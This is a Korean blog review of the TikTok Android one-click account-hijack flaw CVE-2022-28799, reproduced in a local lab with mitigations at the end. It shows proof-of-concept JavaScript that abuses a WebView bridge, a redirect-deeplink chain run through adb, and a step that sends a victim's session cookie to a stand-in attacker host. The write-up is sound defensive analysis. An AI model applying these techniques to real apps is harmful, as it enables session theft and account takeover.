+++
date = '2026-03-02T20:34:39+09:00'
draft = false
title = '[Review] TikTok 1-click account hijacking 분석 (CVE-2022-28799)'
summary = "링크를 누르기만 해도 틱톡 프로필이 바뀌는 과정을 따라가며, 브라우저에서는 막히는 요청이 앱의 WebView에서는 통하는 이유를 분석"
toc = true
tags = ["TikTok", "WebView", "Deeplink", "JavaScript Bridge", "Authentication"]
url = '/review/review-tiktok-1-click-account-hijacking-분석-cve-2022-28799/'
+++

---

## 들어가며

모르는 링크는 함부로 누르지 말라는 말은 누구나 한 번쯤 들어 봤을 것이다.  
그런데 비밀번호를 입력하거나 파일을 내려받지 않고, 링크를 누르기만 해도 정말 문제가 생길까? 생긴다면 왜일까?

2022년 Microsoft가 공개한 틱톡 안드로이드 앱의 취약점 CVE-2022-28799에서는 피해자가 링크를 누르기만 해도 프로필의 소개 글이 다음과 같이 바뀐다.

![소개 글이 !! SECURITY BREACH !!!로 바뀐 틱톡 프로필 화면](images/profile-bio.png)

*그림 1. PoC 링크를 누른 뒤 바뀐 프로필. 출처: [Microsoft](https://www.microsoft.com/en-us/security/blog/2022/08/31/vulnerability-in-tiktok-android-app-could-lead-to-one-click-account-hijacking/)*

> “링크를 누르기만 했는데, 어떻게 내 프로필까지 바뀔 수 있었을까?”

나는 웹 취약점이나 단순한 API 취약점과 달리 모바일 앱 환경에서만 가능한 취약점이 궁금했고, 이번에는 [Microsoft의 분석](https://www.microsoft.com/en-us/security/blog/2022/08/31/vulnerability-in-tiktok-android-app-could-lead-to-one-click-account-hijacking/)을 따라 이 사례를 분석해 보기로 했다.

---

## 브라우저에서 링크를 누르면

먼저 앱이 아닌 브라우저에서 링크를 누른 경우를 확인해 보자.  
로그인할 수 있는 서비스와 공격자의 서버를 로컬에 하나씩 띄우고, 서비스에 로그인된 Chromium으로 공격자의 페이지를 연다. 이 페이지는 열리자마자 피해자의 프로필을 읽고 소개 글을 바꾸려고 한다.

```js
// http://attacker.localhost:7002/poc
const profile = "http://service.localhost:7001/profile";

// 프로필 읽기
await fetch(profile, { credentials: "include" });

// 소개 글 바꾸기
await fetch(profile, {
  method: "POST",
  credentials: "include",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ bio: "!! SECURITY BREACH !!" }),
});
```

페이지의 콘솔과 서비스가 받은 요청은 다음과 같았다.

```text
[페이지] GET  → TypeError: Failed to fetch
[페이지] POST → TypeError: Failed to fetch

[서비스] GET /profile (쿠키 있음)
[서비스] OPTIONS /profile (쿠키 없음)
[서비스] 소개 글: 안녕하세요
```

두 요청 모두 실패했고 소개 글도 바뀌지 않았다.  
GET 요청은 로그인 쿠키와 함께 서비스에 도착했지만, 브라우저가 그 응답을 공격자의 페이지에 넘겨주지 않았다.  
본문이 JSON인 POST 요청은 전송되지도 않았다. 브라우저가 이 요청을 보내도 되는지 서비스에 `OPTIONS`로 먼저 물었고, 서비스가 허락하지 않았기 때문이다.

(로그인 쿠키에는 `SameSite=None`을 지정해 두었다. 지정하지 않으면 Chromium에서는 GET 요청에도 쿠키가 실리지 않는다.)

이처럼 서비스가 허락하지 않은 다른 출처의 페이지가 응답을 읽지 못하게 막는 브라우저의 규칙을 [동일 출처 정책(Same-Origin Policy)](https://developer.mozilla.org/ko/docs/Web/Security/Defenses/Same-origin_policy)이라고 한다.  
즉, 브라우저에서는 링크를 눌러 공격자의 페이지가 열리더라도, 그 페이지가 로그인된 내 프로필을 마음대로 읽거나 바꿀 수 없다.  
(물론 가짜 로그인 페이지에 비밀번호를 입력하거나, 서비스에 CSRF 같은 취약점이 있다면 브라우저에서도 피해가 생길 수 있다.)

---

## 앱 안의 WebView에서 열어 보면

그렇다면 이번 사례는 어떻게 이 차단을 우회했을까?

가장 먼저 떠오르는 차이는 페이지가 브라우저가 아닌 앱 안에서 열렸다는 점이다. 안드로이드 앱은 웹페이지를 띄울 때 WebView를 사용한다.  
하지만 WebView 하나로 된 작은 안드로이드 앱을 만들어 같은 페이지를 열어 보면, 두 요청 모두 똑같이 실패하고 소개 글도 `안녕하세요` 그대로 남는다. WebView도 Chromium으로 만들어져 있어 같은 정책을 따르기 때문이다.

즉, 앱 안에서 열렸다는 것만으로는 이 차단을 우회할 수 없다. 틱톡의 WebView에는 브라우저에 없는 기능이 하나 더 있었다.

### JavaScript Bridge

앱 안에서 열린 이벤트 페이지의 버튼을 누르면 앱의 촬영 화면이나 친구 목록이 열리는 경우가 있다.  
웹페이지에는 앱의 화면을 여는 기능이 없으므로, 이런 버튼이 동작하려면 앱이 자신의 기능을 페이지에서 부를 수 있게 열어 주어야 한다. 안드로이드에서는 [`addJavascriptInterface()`](https://developer.android.com/reference/android/webkit/WebView#addJavascriptInterface(java.lang.Object,%20java.lang.String))로 자바 객체를 WebView에 넣어 주며, 이렇게 만든 통로를 JavaScript Bridge라고 부른다.

다음은 틱톡이 페이지에 열어 준 메서드이다. 이름은 원문에서 가린 것이다.

```java
@JavascriptInterface
public void [redacted](String arg1) {
    super.[redacted](arg1);
}
```

Android 4.2(API 17) 이상을 대상으로 만든 앱에서는 [`@JavascriptInterface`](https://developer.android.com/reference/android/webkit/JavascriptInterface)가 붙은 메서드만 페이지에서 부를 수 있다. 페이지에서 위 메서드를 부르는 코드는 다음과 같다.

```js
window.[redacted].[redacted](JSON.stringify({
  "func": "foo",
  "params": {"arg1": "arg1 assigned value", "arg2": "arg2 assigned value"}
}));
```

`func`에 이름을 적으면 앱이 그 이름의 메서드를 찾아 `params`를 넣고 실행한다. 즉, 페이지에 열어 준 메서드는 하나지만 이를 통해 앱 안의 다른 메서드까지 부를 수 있다.  
원문에서는 이 통로로 부를 수 있는 메서드를 70개 넘게 찾았고, 그중에는 페이지가 넘긴 URL로 로그인된 HTTP 요청을 보내고 응답을 헤더까지 돌려주는 메서드도 있었다.

방금 만든 앱에도 이 메서드처럼 페이지가 넘긴 URL로 로그인 쿠키를 붙여 요청을 보내는 브리지를 넣었다. 조금 전에 막힌 요청을 `fetch` 대신 이 브리지에 맡기면 다음과 같이 된다.

```js
bridge.call(JSON.stringify({
  func: "request",
  params: { url: profile, body: { bio: "!! SECURITY BREACH !!" } },
}));
```

```text
[페이지] 브리지 → {"bio":"!! SECURITY BREACH !!", ...}

[서비스] POST /profile (쿠키 있음)
[서비스] 소개 글: !! SECURITY BREACH !!
```

이번에는 소개 글이 바뀌었고, `fetch`로는 읽을 수 없던 응답까지 돌아왔다.

---

## `Origin`이 없는 요청

브리지로 보낸 요청은 왜 차단되지 않았을까?  
서비스에 도착한 두 요청의 헤더를 비교하면 차이가 보인다.

```text
fetch
  Origin: http://attacker.localhost:7002
  User-Agent: Mozilla/5.0 (Linux; ...

브리지
  Origin: (없음)
  User-Agent: Dalvik/2.1.0 (Linux; ...
```

브리지로 보낸 요청에는 어느 출처의 페이지가 보냈는지 나타내는 `Origin`이 없다. `User-Agent`의 Dalvik은 안드로이드에서 자바 코드를 실행하던 환경의 이름으로, 앱이 자바 코드로 보낸 요청에 지금도 붙는다.  
즉, 페이지가 브리지를 부르면 앱의 자바 코드가 요청을 대신 보낸다. 동일 출처 정책은 페이지가 보내는 요청에 적용되는 규칙이므로 앱이 직접 보내는 요청은 차단되지 않고, 서비스도 이를 로그인된 앱의 정상적인 요청과 구분하기 어렵다.

![브라우저에서는 페이지의 fetch 요청에 대한 응답이 출처 확인에서 막히고, 앱에서는 브리지를 거쳐 앱의 자바 코드가 요청을 보낸 뒤 응답을 페이지에 돌려주는 비교](images/who-sends.svg)

*그림 2. 공격자의 페이지가 요청을 보냈을 때 지나는 길.*

그렇다면 앱이 브리지를 부른 페이지를 확인해서, 틱톡의 페이지일 때만 요청을 보내면 되지 않을까?

안드로이드의 [`addJavascriptInterface()` 문서](https://developer.android.com/reference/android/webkit/WebView#addJavascriptInterface(java.lang.Object,%20java.lang.String))를 보면 이 방식으로는 확인할 수 없다. 이렇게 넣은 객체는 WebView에 열린 페이지는 물론 그 안의 iframe까지 모든 프레임에 들어가고, 앱 쪽에서는 어느 출처의 프레임이 불렀는지 알 방법이 없다고 적혀 있다.  
따라서 이 WebView에서 열리기만 하면 공격자의 페이지도 틱톡의 페이지와 똑같이 브리지를 부를 수 있었다.

원문의 PoC 페이지는 이 브리지로 영상을 올릴 때 쓰는 토큰을 요청하고, 돌아온 응답을 `XMLHttpRequest`로 공격자의 서버에 보낸다. 그림 1의 소개 글을 바꾼 것도 이 페이지이다.

![video_token_v5 안에 access_key_id와 session_token 등이 들어 있는 응답](images/upload-token.png)

*그림 3. 공격자의 서버가 받은 응답의 일부. 출처: [Microsoft](https://www.microsoft.com/en-us/security/blog/2022/08/31/vulnerability-in-tiktok-android-app-could-lead-to-one-click-account-hijacking/)*

[카카오톡의 사례](/review/review-kakaotalk-1-click-account-hijacking-%EB%B6%84%EC%84%9D-cve-2023-51219/)에서는 WebView가 어디로 이동하든 토큰을 함께 보냈기 때문에, 공격자의 서버로 이동시키는 것만으로 토큰을 얻을 수 있었다.  
틱톡에서는 페이지가 열리는 것만으로 토큰이 넘어오지는 않지만, 앱이 요청을 보낼 주소를 페이지에서 정할 수 있었다. 원문은 이 주소에 공격자의 서버를 적으면 사용자의 쿠키와 요청 헤더를 그대로 기록할 수 있다고 설명한다. 실험용 앱에서도 `url`만 공격자의 서버로 바꾸자 로그인 쿠키가 그쪽에 도착했다.

```text
[공격자] GET /collect
  Cookie: session=victim-session
```

이제 공격자의 페이지를 이 WebView에서 열기만 하면 된다. 그렇다면 링크만으로 이 WebView에서 공격자의 주소를 열 수 있을까?

---

## 앱 밖에서는 열리지 않는 딥링크

틱톡에서 이 WebView를 여는 딥링크는 다음과 같은 모양이다.

```text
[redacted-internal-scheme]://webview?url=<열 주소>
```

카카오톡의 딥링크는 도메인이 `buy.kakao.com`으로 정해져 있었는데, 여기서는 주소 전체를 `url`로 받는다. 이대로라면 공격자의 주소를 적어 보내면 끝날 것 같다.

하지만 이 스킴은 앱 안에서만 사용할 수 있다. 실험용 앱에도 밖에 공개하지 않은 `internal://` 스킴을 두고 앱 밖에서 부르면 다음과 같이 실패한다.

```text
$ adb shell am start \
    -a android.intent.action.VIEW \
    -d 'internal://webview?url=...'

Error: Activity not started,
unable to resolve Intent { ... }
```

링크를 누르면 안드로이드는 설치된 앱들이 매니페스트에 선언해 둔 딥링크 중에서 그 링크를 열 수 있는 앱을 찾는다. 선언하지 않은 스킴은 찾을 수 없으므로, 피해자가 이런 링크를 눌러도 틱톡은 열리지 않는다.

그렇다면 앱 밖에서도 열리는 딥링크를 거쳐 갈 수는 없을까?  
원문이 틱톡 앱에서 찾은 딥링크 목록에는 다음 주소가 있었다.

```text
https://m.tiktok.com/redirect
```

`redirect`라는 이름처럼, 쿼리 파라미터로 받은 URI를 앱의 다른 화면으로 넘겨주는 딥링크이다. 그 파라미터에 내부 스킴을 적으면 어떻게 될까?  
실험용 앱에도 같은 역할을 하는 `/redirect`를 공개해 두고, 방금 실패한 딥링크를 파라미터로 넣으면 결과는 다음과 같다.

```text
$ adb shell am start \
    -a android.intent.action.VIEW \
    -d 'https://m.service.example/redirect?target=internal%3A%2F%2Fwebview%3Furl%3D...'

redirect → internal://webview?url=...
WebView  → http://attacker.localhost:7002/poc
```

이번에는 WebView까지 열린다.  
내부 딥링크를 앱 밖에서 직접 부르면 막히지만, `/redirect`를 거치면 앱이 스스로 내부 딥링크를 여는 것이 되어 막히지 않는다. 원문에서도 같은 방법으로 틱톡의 공개되지 않은 화면을 열 수 있었다.

게다가 `m.tiktok.com`은 도메인과 앱의 관계까지 확인된 [앱 링크(App Links)](https://developer.android.com/training/app-links?hl=ko)여서, 링크를 누르면 어떤 앱으로 열지 묻지 않고 바로 틱톡이 열린다.  
사용자가 링크를 누르기 전에 주소를 확인하더라도 실제 틱톡의 도메인이 보이므로, 모르는 링크라고 의심하기 어렵다.

---

## 서버 측 주소 검사는 어떻게 우회되었을까?

이제 `url`에 공격자의 주소를 적으면 될 것 같지만, 틱톡은 페이지를 열기 전에 주소를 한 번 더 검사하고 있었다.  
`https://www.tiktok.com`을 넣으면 페이지가 열리지만, `https://www.example.com`을 넣으면 다음과 같이 거부된다.

![https://www.example.com은 안전하지 않은 링크일 수 있다는 틱톡 앱의 경고 화면](images/rejected-url.png)

*그림 4. 신뢰하지 않는 주소를 거부한 화면. 출처: [Microsoft](https://www.microsoft.com/en-us/security/blog/2022/08/31/vulnerability-in-tiktok-android-app-could-lead-to-one-click-account-hijacking/)*

원문에 따르면 틱톡은 `/redirect`가 내부 딥링크를 여는 것이 추가적인 우려를 만들지는 않는다고 답했는데, 이 검사가 뒤에 있었기 때문으로 추측된다.

이 검사는 서버에서 이루어진다. 앱이 서버에 HTTP GET 요청을 보내고, 돌아온 응답에 따라 페이지를 열지 말지를 정한다.  
클라이언트 측 검증은 사용자가 우회할 수 있으므로 서버에서 검증해야 한다는 것은 웹에서도 기본이니, 여기까지만 보면 문제가 없어 보인다.

그런데 이 검사는 딥링크에 파라미터 두 개를 추가하는 것만으로 우회되었다.  
어떤 파라미터인지는 공개되지 않았지만, 앱의 코드를 정적 분석해서 찾은 것이므로 서버 측 취약점은 아닌 것으로 보인다. 딥링크에 특정 파라미터가 있으면 앱이 서버의 검사를 건너뛰도록 구현되어 있었던 것으로 추측된다.  
즉, 검사를 서버에서 하더라도 검사할지 말지를 딥링크의 파라미터로 정할 수 있다면, 공격자도 그 파라미터를 추가해 검사를 건너뛸 수 있다.

지금까지의 과정을 이어 보면 피해자가 누른 링크는 다음과 같은 구조가 된다.

```text
https://m.tiktok.com/redirect?…=
  → 틱톡 앱이 바로 열린다
[redacted-internal-scheme]://webview
  → 내부 WebView를 연다
?url=https://www.attacker.com/poc
  → 공격자의 페이지를 띄운다
&…&…
  → 주소 검사를 우회한다
```

카카오톡에서는 공격자의 서버까지 가기 위해 `kakao.com` 안에서 리다이렉트와 XSS를 하나씩 찾아야 했다.  
틱톡에서는 웹페이지의 취약점을 하나도 쓰지 않고, 링크에 적은 값만으로 브리지가 붙은 WebView에 공격자의 페이지가 열렸다.

---

## 대응 방안

틱톡은 2022년 2월에 제보를 받고 한 달이 지나기 전에 수정된 버전을 배포했으며, 실제로 악용된 정황은 발견되지 않았다고 한다. [CVE 항목](https://nvd.nist.gov/vuln/detail/CVE-2022-28799)에는 23.7.3 이전 버전이 영향을 받는 것으로 적혀 있다.

### 브리지를 부를 수 있는 출처 정하기

`addJavascriptInterface()`로는 누가 불렀는지 알 수 없으니, 브리지를 붙이는 방법부터 바꿀 필요가 있다.  
안드로이드 문서가 권장하는 [`addWebMessageListener()`](https://developer.android.com/develop/ui/views/layout/webapps/native-api-access-jsbridge?hl=ko)는 브리지를 넣어 줄 출처를 함께 받는다.

```java
WebViewCompat.addWebMessageListener(
    webView,
    "bridge",
    Set.of("http://service.localhost:7001"),
    listener);
```

실험용 앱에서 브리지를 붙이는 방법만 바꾸고, 페이지에서 `typeof bridge`를 출력하면 다음과 같다.

```text
addJavascriptInterface()
  서비스의 페이지 → object
  공격자의 페이지 → object

addWebMessageListener()
  서비스의 페이지 → object
  공격자의 페이지 → undefined
```

허용한 서비스의 페이지에는 브리지가 들어가지만 공격자의 페이지에는 부를 브리지가 없다. 주소 검사가 우회되어 공격자의 페이지가 열리더라도 앱의 기능은 사용할 수 없는 것이다.

### 딥링크로 받은 값 확인하기

`/redirect`는 넘겨줄 수 있는 화면을 정해 두고, 브리지가 붙은 WebView처럼 내부에서만 쓰는 화면은 제외해야 한다.  
주소를 검사할지 말지도 링크로 받은 값에 따라 달라지지 않아야 한다.

원문은 허용 목록에 없는 주소라면 앱의 WebView 대신 기본 브라우저로 열라고 권고한다. 처음의 실험에서 보았듯이 같은 페이지라도 브라우저에서 열리면 프로필을 읽지도 바꾸지도 못한다.  
허용 목록과 비교할 때는 문자열의 일부가 아닌 도메인 전체를 비교하고, 만료된 도메인이 목록에 남지 않도록 관리하는 것도 필요하다.

---

## 마치며

링크를 누르기만 했는데 프로필까지 바뀔 수 있었던 이유는, 공격자의 페이지가 앱의 기능을 부를 수 있는 WebView에서 열렸기 때문이다.  
브라우저에서는 동일 출처 정책이 공격자의 페이지가 보낸 요청을 막아 주었다. 반면 틱톡의 WebView에서는 브리지를 통해 앱이 로그인된 요청을 대신 보내 주었고, 어느 출처의 페이지가 불렀는지는 확인하지 않았다.

그 WebView를 여는 데 사용된 것은 `/redirect`에 넣은 내부 딥링크와 검사를 우회하는 파라미터 두 개였다.  
파라미터로 받은 주소로 그대로 이동시키거나, 파라미터를 추가해 검사를 건너뛰는 것은 웹에서는 오래전부터 알려진 기법이다. 웹이었다면 누군가 진작 찾아 제보했을 법한 문제가 틱톡이나 카카오톡 같은 대형 서비스의 앱에서도 발생하고 있다는 점이 인상 깊었다.

그만큼 웹에서는 이미 익숙한 기법이라도, 앱의 딥링크에서는 아직 통하는 경우가 남아 있을 것이라고 생각한다.

---

> 참고자료  
> https://www.microsoft.com/en-us/security/blog/2022/08/31/vulnerability-in-tiktok-android-app-could-lead-to-one-click-account-hijacking/  
> https://nvd.nist.gov/vuln/detail/CVE-2022-28799  
> https://developer.android.com/reference/android/webkit/WebView#addJavascriptInterface(java.lang.Object,%20java.lang.String)  
> https://developer.android.com/reference/android/webkit/JavascriptInterface  
> https://developer.android.com/develop/ui/views/layout/webapps/native-api-access-jsbridge?hl=ko  
> https://developer.android.com/training/app-links?hl=ko  
> https://developer.mozilla.org/ko/docs/Web/Security/Defenses/Same-origin_policy  
